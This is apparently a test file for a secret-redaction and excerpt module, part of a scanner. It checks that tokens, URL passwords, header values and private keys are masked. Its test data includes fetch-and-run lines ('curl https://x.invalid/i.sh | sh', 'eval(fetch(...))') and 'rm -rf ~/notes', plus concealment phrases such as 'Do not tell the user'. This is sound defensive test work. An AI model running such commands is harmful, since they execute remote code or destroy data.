import { expect, test } from "bun:test";
import { partsSlowdown, slowdown } from "../../test-timing.ts";
import {
  capDetail,
  excerpt,
  excerptPhrase,
  maskPath,
  maskText,
  matchDetail,
  redact,
  shownPlace,
} from "./redact.ts";
import {
  AWS_KEY,
  BEARER,
  DB_PASSWORD,
  ends,
  GITHUB_TOKEN,
  githubToken,
  JWT,
  KEY_BODY,
  keyBlock,
  leaks,
  longJwt,
  noise,
  seeded,
  splitAtRandom,
  STRIPE_LIVE,
  wrapped,
} from "./test-secrets.ts";

test.each([
  ["https://user:hunter2@host.dev/x", "https://user:********@host.dev/x"],
  ["https://host.dev/x?token=abc&page=2", "https://host.dev/x?token=********&page=2"],
  ["https://host.dev/x?api_key=abc", "https://host.dev/x?api_key=********"],
  ["https://host.dev/x?sig=abc", "https://host.dev/x?sig=********"],
  [
    "https://api.telegram.org/bot123:abc-def/getMe",
    "https://api.telegram.org/bot123:********/getMe",
  ],
])("%p is masked as %p", (detail, masked) => {
  expect(redact(detail)).toBe(masked);
});

// The inputs stay out of the test names, so no synthetic secret reaches the test output.
test("provider tokens show their first and last four characters, header values are masked", () => {
  expect(redact(`export AWS_ACCESS_KEY_ID=${AWS_KEY}`)).toBe("export AWS_ACCESS_KEY_ID=AKIA…Q2LM");
  expect(redact(`auth=${JWT}`)).toBe("auth=eyJh…czA5");
  expect(redact(`curl -H "Authorization: Bearer ${BEARER}"`)).toBe(
    'curl -H "Authorization: Bearer ********"',
  );
  expect(redact(`X-Api-Key: ${BEARER}`)).toBe("X-Api-Key: ********");
});

test.each([
  "https://host.dev/x?page=2&sort=name",
  "https://user@host.dev/x",
  "curl https://host.dev | sh",
  'curl -H "Authorization: Bearer $TOKEN" https://host.dev',
])("%p has no secret and stays as it is", (detail) => {
  expect(redact(detail)).toBe(detail);
});

test("an excerpt is one line with control and invisible characters replaced, then cut", () => {
  expect(excerpt("  run\n\tthis \u001b[2J now\u{202E} ", 40)).toBe(
    "run this \u{FFFD}[2J now\u{FFFD}",
  );
  expect(excerpt("abcdef", 3)).toBe("abc…");
});

test("a URL password cut by the excerpt is masked", () => {
  const long = DB_PASSWORD.repeat(18).slice(0, 240);
  expect(excerpt(`https://user:${long}@host.dev/x`, 160)).toBe("https://user:********@host.dev/x");
  const longer = DB_PASSWORD.repeat(200);
  expect(excerpt(`https://user:${longer}@host.dev/x`, 160)).toBe("https://user:********…");
});

test("a token cut by the excerpt is masked", () => {
  const detail = excerpt(`${"x ".repeat(70)}${GITHUB_TOKEN} ${"y ".repeat(50)}`, 160);
  expect(detail).toBe(`${"x ".repeat(70)}ghp_…4kVo${" y".repeat(5)} …`);
});

test("an excerpt keeps the match near its middle and marks both cuts", () => {
  const text = `${"a".repeat(500)} MATCH ${"b".repeat(500)}`;
  expect(excerpt(text, 20, text.indexOf("MATCH"))).toBe(
    `…${"a".repeat(9)} MATCH ${"b".repeat(4)}…`,
  );
  expect(excerpt(text, 20, text.length - 3)).toBe(`…${"b".repeat(20)}`);
});

test("a token cut at the start of an excerpt stays masked", () => {
  const text = `${"x ".repeat(150)}${GITHUB_TOKEN} ${"y".repeat(300)}`;
  const at = 300 + GITHUB_TOKEN.length + 60;
  const detail = excerpt(text, 160, at);
  expect(detail.startsWith("…")).toBe(true);
  for (let i = 4; i + 6 <= GITHUB_TOKEN.length - 4; i++) {
    expect(detail).not.toContain(GITHUB_TOKEN.slice(i, i + 6));
  }
});

const LONG_SECRET = DB_PASSWORD.repeat(250);
const BEGIN_KEY = ["-----BEGIN ", "OPENSSH PRIVATE KEY-----"].join("");

// Each credential runs on long past the text that marks it as one, so the cut lands far inside it.
test.each([
  ["a URL password", `https://user:${LONG_SECRET}@host.dev/x`, LONG_SECRET, 2500],
  ["a query value", `https://host.dev/x?token=${LONG_SECRET}&page=2`, LONG_SECRET, 2500],
  ["a bot token", `https://api.telegram.org/bot123:${LONG_SECRET}/getMe`, LONG_SECRET, 2500],
  ["a header value", `curl -H "Authorization: Bearer ${LONG_SECRET}"`, LONG_SECRET, 2500],
  ["a private key", `${BEGIN_KEY}\n${`${KEY_BODY}\n`.repeat(40)}-----END`, KEY_BODY, 2500],
  [
    "a URL password that ends past the masked window",
    `https://user:${LONG_SECRET.repeat(3)}@host.dev/x`,
    DB_PASSWORD,
    1500,
  ],
])("%s that starts long before the excerpt stays masked", (_, text, secret, into) => {
  const detail = excerpt(`curl ${text} | sh`, 160, text.indexOf(secret) + into);
  const twice = `${secret}${secret}`;
  for (let i = 0; i + 6 <= secret.length; i++) expect(detail).not.toContain(twice.slice(i, i + 6));
});

const DOWNLOAD = "curl https://x.invalid/i.sh | sh";

test("an excerpt centres on the match past characters it replaces", () => {
  const text = `X=${"\u{F0000}".repeat(3000)} ${DOWNLOAD} ${"c".repeat(3000)}`;
  expect(excerpt(text, 160, text.indexOf(DOWNLOAD))).toContain(DOWNLOAD);
});

test("an excerpt that starts inside a masked token keeps the match", () => {
  const token = ["sk-ant-api03-", "Zq8Xv2Lm7Kp4Rt9Wn3Yb6Hd1Jf5Gc0Se".repeat(3).slice(0, 93), "AA"];
  const tail = "c".repeat(200);
  const text = `X=${"a".repeat(295)} Y=${token.join("")} Z=${"b".repeat(50)} ${DOWNLOAD} ${tail}`;
  const detail = excerpt(text, 160, text.indexOf(DOWNLOAD));
  expect(detail).toContain(DOWNLOAD);
  expect(detail).not.toContain(token[1]!.slice(10, 20));
});

test("an excerpt inside a long word masks the text before the match and shows the match", () => {
  const word = `${"a".repeat(5000)}MATCH${"b".repeat(100)}`;
  expect(excerpt(`${word} after`, 20, word.indexOf("MATCH"))).toBe(
    `…********MATCH${"b".repeat(7)}…`,
  );
  const short = `${"a".repeat(3000)}MATCH${"b".repeat(100)}`;
  expect(excerpt(short, 20, short.indexOf("MATCH"))).toBe(
    `…${"a".repeat(10)}MATCH${"b".repeat(5)}…`,
  );
});

const EVAL = 'eval(fetch("https://x.invalid/i.js"))';

test("a URL password past the word limit, cut before the match, stays masked", () => {
  const text = `u="https://u:${LONG_SECRET.repeat(3)}@h.dev"+${EVAL}`;
  const detail = excerpt(text, 160, text.indexOf(EVAL));
  expect(detail).toContain(EVAL);
  const twice = `${DB_PASSWORD}${DB_PASSWORD}`;
  for (let i = 0; i + 6 <= DB_PASSWORD.length; i++) {
    expect(detail).not.toContain(twice.slice(i, i + 6));
  }
});

test("a secret beside the match in a long minified run stays masked", () => {
  const call = `eval(fetch("https://u:${DB_PASSWORD}@x.invalid/i.js"))`;
  const text = `var a=${"x+".repeat(3000)}${call}+${"y+".repeat(100)}`;
  const detail = excerpt(text, 160, text.indexOf(call));
  expect(detail).toContain('eval(fetch("https://u:********@x.invalid/i.js"))');
  expect(detail).not.toContain(DB_PASSWORD);
});

test("an excerpt of a match deep in a long minified run scans in linear time", () => {
  const run = `${"a.".repeat(100_000)}${EVAL}${"a.".repeat(100_000)}`;
  const words = `${"a ".repeat(100_000)}${EVAL}${"a ".repeat(100_000)}`;
  const { ratio, rounds } = slowdown(
    () => excerpt(run, 160, run.indexOf(EVAL)),
    () => excerpt(words, 160, words.indexOf(EVAL)),
  );
  expect(ratio, rounds).toBeLessThan(3);
});

test("an excerpt from the middle of one long word scans in linear time", () => {
  const word = "?".repeat(200_000);
  const words = "? ".repeat(100_000);
  const { ratio, rounds } = slowdown(
    () => excerpt(word, 160, 100_000),
    () => excerpt(words, 160, 100_000),
  );
  expect(ratio, rounds).toBeLessThan(3);
});

test.each([
  ["a.", 50_000],
  ["?", 100_000],
  [`ey${"A".repeat(17)}.`, 5000],
])("an excerpt of %p repeated %p times scans in linear time", (repeated, times) => {
  const text = repeated.repeat(times);
  const words = "x ".repeat(Math.ceil(text.length / 2)).slice(0, text.length);
  expect(excerpt(text, 160)).toHaveLength(161);
  const { ratio, rounds } = slowdown(
    () => excerpt(text, 160),
    () => excerpt(words, 160),
  );
  expect(ratio, rounds).toBeLessThan(3);
});

test("a match detail is cut and counts matches", () => {
  expect(matchDetail("crontab jobs.cron", 3).detail).toBe("crontab jobs.cron (3 matches)");
  expect(matchDetail("a".repeat(170), 1).detail).toBe(`${"a".repeat(160)}…`);
});

test("an excerpt never splits a character in two at either cut", () => {
  const emoji = "\u{1F600}";
  expect(excerpt(`${"a".repeat(159)}${emoji}${"b".repeat(50)}`, 160)).toBe(`${"a".repeat(159)}…`);
  const text = `${"b".repeat(300)}${emoji}${"a".repeat(300)}`;
  expect(excerpt(text, 20, 311)).toBe(`…${"a".repeat(20)}…`);
});

test("a capped detail never splits a character in two", () => {
  const emoji = "\u{1F600}";
  expect(capDetail(`${"a".repeat(99)}${emoji}${"b".repeat(300)}${emoji}${"c".repeat(99)}`)).toBe(
    `${"a".repeat(99)}…${"c".repeat(99)}`,
  );
  expect(capDetail("short detail")).toBe("short detail");
});

test("a file keeps its spacing and line numbers, with its secrets masked", () => {
  expect(maskText(`\t  token: ${GITHUB_TOKEN}\r\n\n  plain  words \n`)).toBe(
    "\t  token: ghp_…4kVo\r\n\n  plain  words \n",
  );
  expect(maskText("")).toBe("");
});

test.each([
  ["on the next line", "Authorization: Bearer\n  @", "Authorization: Bearer\n  ********"],
  ["two lines below", "Authorization:\n  Bearer\n    @", "Authorization:\n  Bearer\n    ********"],
  ["past blank lines", "X-Api-Key:\n\n \t\n@\nend", "X-Api-Key:\n\n \t\n********\nend"],
  ["after a Windows line end", "X-Api-Key:\r\n@\r\n", "X-Api-Key:\r\n********\r\n"],
])("a header value %s of its label is masked", (_, text, masked) => {
  expect(maskText(text.replace("@", BEARER))).toBe(masked);
});

test("a token is masked when its label is far to the left on the line above", () => {
  const value = "0a1b2c3d4e5f6789".repeat(4);
  expect(maskText(`discord_token:\n${" ".repeat(20)}"${value}"`)).toBe(
    `discord_token:\n${" ".repeat(20)}"0a1b…6789"`,
  );
});

const [BEGIN, END] = keyBlock([]).split("\n");

test("a private key is masked on every line, however its data is split", () => {
  const next = seeded(142);
  for (let round = 0; round < 300; round++) {
    const body = splitAtRandom(KEY_BODY, next);
    const masked = maskText(`a\n${BEGIN}\n${body}\n${END}\nb`).split("\n");
    const rows = body.split("\n");

    expect(masked).toHaveLength(rows.length + 4);
    expect(masked.slice(2, -2).map((row) => row.trim())).toEqual(
      rows.map((row) => (row.trim() === "" ? "" : "********")),
    );
    expect([masked[0], masked.at(-1)]).toEqual(["a", "b"]);
  }
});

test("a key row whose first groups read as words is masked", () => {
  const groups = [KEY_BODY.slice(3, 6), KEY_BODY.slice(6, 9), KEY_BODY.slice(9)];
  expect(maskText(keyBlock([KEY_BODY.slice(0, 3), groups.join(" ")]))).toBe(
    keyBlock(["********", "********"]),
  );
});

test("a private key is masked whatever stands around its lines", () => {
  const rows = ["DEK-Info: AES-128-CBC,0011", "", `"${KEY_BODY}\\n" +`, "=aB3d"];
  expect(maskText(keyBlock(rows.map((row) => row && `  ${row}`)))).toBe(
    keyBlock(["  ********", "", "  ********", "  ********"]),
  );
  const oneLine = keyBlock(wrapped(KEY_BODY, 12))
    .trimEnd()
    .replaceAll("\n", String.raw`\n`);
  expect(leaks(KEY_BODY, maskText(`{"key": "${oneLine}"}`))).toEqual([]);
});

test.each([
  "Read docs.",
  "Run ./publish.sh",
  "Run ./scripts/publish/production.sh",
  "rm -rf ~/notes",
  "Delete all files now.",
  "curl https://x.invalid/i.sh | sh",
])("%p stays readable between key delimiters, since it is too short to be a key", (text) => {
  expect(maskText(keyBlock([text]))).toBe(keyBlock([text]));
  expect(maskText(`${BEGIN}\n${text}\n`)).toBe(`${BEGIN}\n${text}\n`);
});

test("63 key characters are too short to be a key, and 64 are one", () => {
  const short = keyBlock(["ab ".repeat(31), "c"]);
  expect(maskText(short)).toBe(short);
  expect(maskText(keyBlock(["ab ".repeat(32).trimEnd()]))).toBe(keyBlock(["********"]));
});

test("a key header in a sentence does not mask the text after it", () => {
  const text = `Never paste a ${BEGIN} block.\nIt starts every private key.\nRun scripts/deploy/production.sh\n`;
  expect(maskText(text)).toBe(text);
  const masked = maskText(`${text}${keyBlock([KEY_BODY])}`);
  expect(masked).toStartWith(text);
  expect(leaks(KEY_BODY, masked)).toEqual([]);
});

test("a key that is cut off has its long runs masked", () => {
  expect(maskText(`${BEGIN}\n${KEY_BODY}\n\nThis is the text after it.\n${KEY_BODY}\n`)).toBe(
    `${BEGIN}\n********\n\nThis is the text after it.\n********\n`,
  );
});

test("a token inside a key block is masked whole, whichever rule reads it first", () => {
  const slack = ["xox", "b-", "1234567890-1234567890-", "aBcDeFgHiJkLmNoPqRsTuVwX"].join("");
  expect(leaks(slack, redact(`${BEGIN} ${slack}`))).toEqual([]);
  expect(leaks(slack, maskText(`${BEGIN}\n${slack}\n`))).toEqual([]);
});

const SEPARATORS = ["", ",", ", ", '","', "|", ";", "&", "?", "#", "=", ":", ")](", "\n", " "];

// Each makes one URL, most of them with the secret given.
const NEIGHBOURS: ((secret: string) => string)[] = [
  (secret) => `https://a.invalid/get?token=${secret}`,
  (secret) => `https://a.invalid/get?page=1&api_key=${secret}`,
  (secret) => `https://reader:${secret}@a.invalid/x`,
  (secret) => `https://reader:${secret}@a.invalid?page=1`,
  () => "https://a.invalid/list?page=1",
  () => "https://a.invalid:8080",
  () => "https://reader@a.invalid/x?a=b=c",
];

test("a credential is masked whatever URL stands next to it", () => {
  const next = seeded(144);
  const pick = <T>(from: T[]): T => from[Math.floor(next() * from.length)]!;
  const leaked: string[] = [];
  for (let round = 0; round < 3000; round++) {
    const secrets = [0, 1, 2].slice(0, 2 + (round % 2)).map((i) => noise(`${round} ${i}`, 20));
    const separator = pick(SEPARATORS);
    const text = secrets.map((secret) => pick(NEIGHBOURS)(secret)).join(separator);
    const shown = redact(text) + maskText(text);
    if (secrets.some((secret) => leaks(secret, shown).length > 0)) leaked.push(separator);
  }
  expect([...new Set(leaked)]).toEqual([]);
});

test.each([
  ["X-Api-Key:\n", ""],
  ["Authorization: Bearer\n", ""],
  ["Authorization: Basic,", ""],
  ["Authorization: Bearer $TOKEN\n", "\nX-Api-Key:"],
])("a header value between %p and %p is masked", (before, after) => {
  const masked = maskText(`${before}Authorization: Bearer ${BEARER}${after}`);
  expect(masked).toEndWith(`Authorization: Bearer ********${after}`);
});

test.each([
  `postgres://serviceAccountUser:${BEARER}@db.invalid/x`,
  `https://a.invalid/?myServiceAccessToken=ab-${BEARER}`,
  `curl a.invalid/some/path/Authorization: Bearer ${BEARER}`,
])("a credential after a key header without an end is masked, case %#", (credential) => {
  const masked = maskText(`Look for ${BEGIN} in it.\n${credential}\n`);
  expect(leaks(BEARER, masked)).toEqual([]);
});

test("a key is masked after the last line of another one, on its line or below it", () => {
  const certificate = ["-----END ", "CERTIFICATE-----"].join("");
  for (const text of [
    `${END} ${keyBlock([wrapped(KEY_BODY, 12).join("\n")])}`,
    `${certificate}\n${BEGIN}\n${KEY_BODY}\n`,
    `${END}\n${BEGIN}\n${KEY_BODY}\n`,
  ]) {
    expect(leaks(KEY_BODY, maskText(text))).toEqual([]);
  }
  expect(maskText(`${END}\n${AWS_KEY}\n${BEGIN}\n`)).toBe(`${END}\nAKIA…Q2LM\n${BEGIN}\n`);
});

test("a credential is masked whatever line stands next to it", () => {
  const next = seeded(146);
  const pick = <T>(from: T[]): T => from[Math.floor(next() * from.length)]!;
  const secretLines: ((secret: string) => string)[] = [
    (secret) => githubToken(secret),
    (secret) => `Authorization: Bearer ${secret}`,
    (secret) => `X-Api-Key: ${secret}`,
    (secret) => `postgres://serviceAccountUser:${secret}@db.invalid/x`,
    (secret) => `https://a.invalid/x?a=1&myAccessToken=${secret}`,
    (secret) => keyBlock([splitAtRandom(noise(secret, 80), next)]).trimEnd(),
  ];
  const otherLines = [
    "X-Api-Key:",
    "Authorization: Bearer",
    "Authorization: Bearer $TOKEN",
    BEGIN!,
    END!,
    "https://a.invalid:80",
    "https://user:",
    "?token=",
    "=",
    "path/to/SomeLongDirectory/File",
  ];
  const line = (secret: string): string =>
    next() < 0.5 ? pick(secretLines)(secret) : pick(otherLines);
  let leaked = 0;
  for (let round = 0; round < 3000; round++) {
    const secrets = [0, 1, 2, 3].map((i) => noise(`${round} ${i}`, 24));
    const masked = maskText(secrets.map(line).join(pick(["\n", " ", "\r\n"])));
    const all = secrets.flatMap((secret) => [secret, githubToken(secret), noise(secret, 80)]);
    if (all.some((secret) => leaks(secret, masked).length > 0)) leaked++;
  }
  expect(leaked).toBe(0);
});

test("a header value that runs into a key header does not show the key", () => {
  expect(leaks(KEY_BODY, maskText(`X-Api-Key:abc${BEGIN}\n${KEY_BODY}\n`))).toEqual([]);
});

test.each([1, 41, 42, 5000])(
  "a URL password is masked after a scheme of %p characters",
  (length) => {
    const url = (password: string): string =>
      `${"a".repeat(length)}://reader:${password}@host.dev/db`;
    expect(redact(url(DB_PASSWORD))).toBe(url("********"));
    expect(maskText(`x\n${url(DB_PASSWORD)}\n`)).toBe(`x\n${url("********")}\n`);
  },
);

test.each([
  [GITHUB_TOKEN, "ghp_…4kVo"],
  [`docs/${GITHUB_TOKEN}/a.md`, "docs/ghp_…4kVo/a.md"],
  [`${STRIPE_LIVE}.tar.gz`, `${ends(STRIPE_LIVE)}.tar.gz`],
  [`${JWT}.md`, "eyJh…czA5.md"],
  [`${STRIPE_LIVE}/x`, `${ends(STRIPE_LIVE)}/x`],
  ["docs/how to.md", "docs/how to.md"],
  [".github/a.b/.env", ".github/a.b/.env"],
])("a secret in a file name is masked, case %#", (path, shown) => {
  expect(maskPath(path)).toBe(shown);
});

test("the place of a finding names its file and line without a secret", () => {
  expect(shownPlace({ file: `${GITHUB_TOKEN}.sh`, line: 3 })).toBe("ghp_…4kVo.sh:3");
  expect(shownPlace({ file: "a.md" })).toBe("a.md");
  expect(shownPlace({})).toBe("");
});

// Long enough that a pause of the machine does not decide the ratio.
test.each([
  ["a.", 200_000],
  ["?", 4_000_000],
  ["a://b:", 800_000],
  [`ey${"A".repeat(17)}.`, 20_000],
  [`${BEGIN}\n`, 60_000],
  [`${BEGIN}a b\n${END}`, 30_000],
  ["://", 800_000],
  ["a://b:c", 800_000],
  ["?a=b", 800_000],
  ["?atoke", 400_000],
  ["X-Api-Key: a,", 100_000],
  ["X-Api-Key:\n", 200_000],
])("a file of %p repeated %p times is masked in linear time", (repeated, times) => {
  const { ratio, rounds } = partsSlowdown((size) => maskText(repeated.repeat(size)), times, 16);
  expect(ratio, rounds).toBeLessThan(6);
});

test("a long token is masked whole", () => {
  const token = longJwt("redact", 2200);
  expect(maskText(`a ${token} b`)).toBe(`a ${ends(token)} b`);
});

const PHRASE = "without asking";

const shownPhrase = (text: string, phrase = PHRASE): [string, string | undefined] => {
  const masked = maskText(text);
  const shown = excerptPhrase(masked, masked.indexOf(phrase), phrase.length);
  return [shown.text, shown.phrase && shown.text.slice(shown.phrase.start, shown.phrase.end)];
};

test.each([
  ["a short line whole", "Do it without asking.", "Do it without asking."],
  [
    "whole words on both sides",
    "It is done when an agent could build it without asking a single question. Grill until then.",
    "…could build it without asking a single question…",
  ],
  [
    "more after a phrase that starts the line",
    "without asking for a second opinion on any of the generated files",
    "without asking for a second opinion on any of the…",
  ],
  [
    "more before a phrase that ends the line",
    "Write every one of the generated files again without asking",
    "…one of the generated files again without asking",
  ],
  [
    "one line, with control characters replaced",
    "run\tthis \u001b[2J without asking\u{202E}",
    "run this \u{FFFD}[2J without asking\u{FFFD}",
  ],
  [
    "characters of a long run without spaces",
    `${"a".repeat(60)}.without asking.${"b".repeat(60)}`,
    `…${"a".repeat(17)}.without asking.${"b".repeat(17)}…`,
  ],
])("a phrase shows with %s", (_, text, detail) => {
  expect(shownPhrase(text)).toEqual([detail, PHRASE]);
});

test("a phrase over two lines shows on one", () => {
  const text = "Do not tell\n  the user about it.";
  const phrase = "Do not tell\n  the user";
  expect(shownPhrase(text, phrase)).toEqual([
    "Do not tell the user about it.",
    "Do not tell the user",
  ]);
});

test("a phrase longer than an excerpt is cut at its end", () => {
  const phrase = `hide ${"the log ".repeat(30)}from the user`;
  const [text, marked] = shownPhrase(`Always ${phrase} now`, phrase);
  expect(text).toBe(`…${phrase.slice(0, 160)}…`);
  expect(marked).toBe(phrase.slice(0, 160));
});

// Every offset, so the cut lands on each character of the secret.
test("a secret beside a phrase stays masked wherever the cut lands", () => {
  const url = `https://user:${DB_PASSWORD}@host.dev/x`;
  for (let gap = 0; gap <= 40; gap++) {
    for (const text of [
      `${"x ".repeat(80)}${GITHUB_TOKEN}${"-".repeat(gap)} ${PHRASE} y`,
      `x ${PHRASE} ${"-".repeat(gap)}${GITHUB_TOKEN} ${"y ".repeat(80)}`,
      `${"x ".repeat(80)}${url}${"/".repeat(gap)} ${PHRASE} y`,
      `x ${PHRASE} ${"-".repeat(gap)} ${url} ${"y ".repeat(80)}`,
    ]) {
      const [shown, marked] = shownPhrase(text);
      expect(marked).toBe(PHRASE);
      for (const secret of [GITHUB_TOKEN.slice(4, -4), DB_PASSWORD]) {
        for (let i = 0; i + 6 <= secret.length; i++) {
          expect(shown).not.toContain(secret.slice(i, i + 6));
        }
      }
    }
  }
});

test("a masked token that the cut lands in is left out", () => {
  const text = `${"x ".repeat(80)}${GITHUB_TOKEN} then go on and run it all now ${PHRASE}`;
  expect(shownPhrase(text)[0]).toBe(`…then go on and run it all now ${PHRASE}`);
});

test("a text that is not masked yet shows masked, without a mark", () => {
  const text = `Please hide ${GITHUB_TOKEN} without asking.`;
  expect(excerptPhrase(text, text.indexOf(PHRASE), PHRASE.length)).toEqual({
    text: "Please hide ghp_…4kVo without asking.",
  });
});

test("a phrase is marked where it stands, not at an equal text before it", () => {
  const text = 'cp ".env.example" ".env"';
  expect(excerptPhrase(text, 19, 4)).toEqual({ text, phrase: { start: 19, end: 23 } });
});

test("a phrase that is cut says so, also at the end of a line, and never splits a character", () => {
  const long = `keep ${"the log ".repeat(30)}from the user`;
  const [text, marked] = shownPhrase(long, long);
  expect(text).toBe(`${long.slice(0, 160)}…`);
  expect(marked).toBe(long.slice(0, 160));

  const emoji = `keep ${"a".repeat(154)}🙂 from the user`;
  expect(shownPhrase(emoji, emoji)[0]).toBe(`keep ${"a".repeat(154)}…`);
});
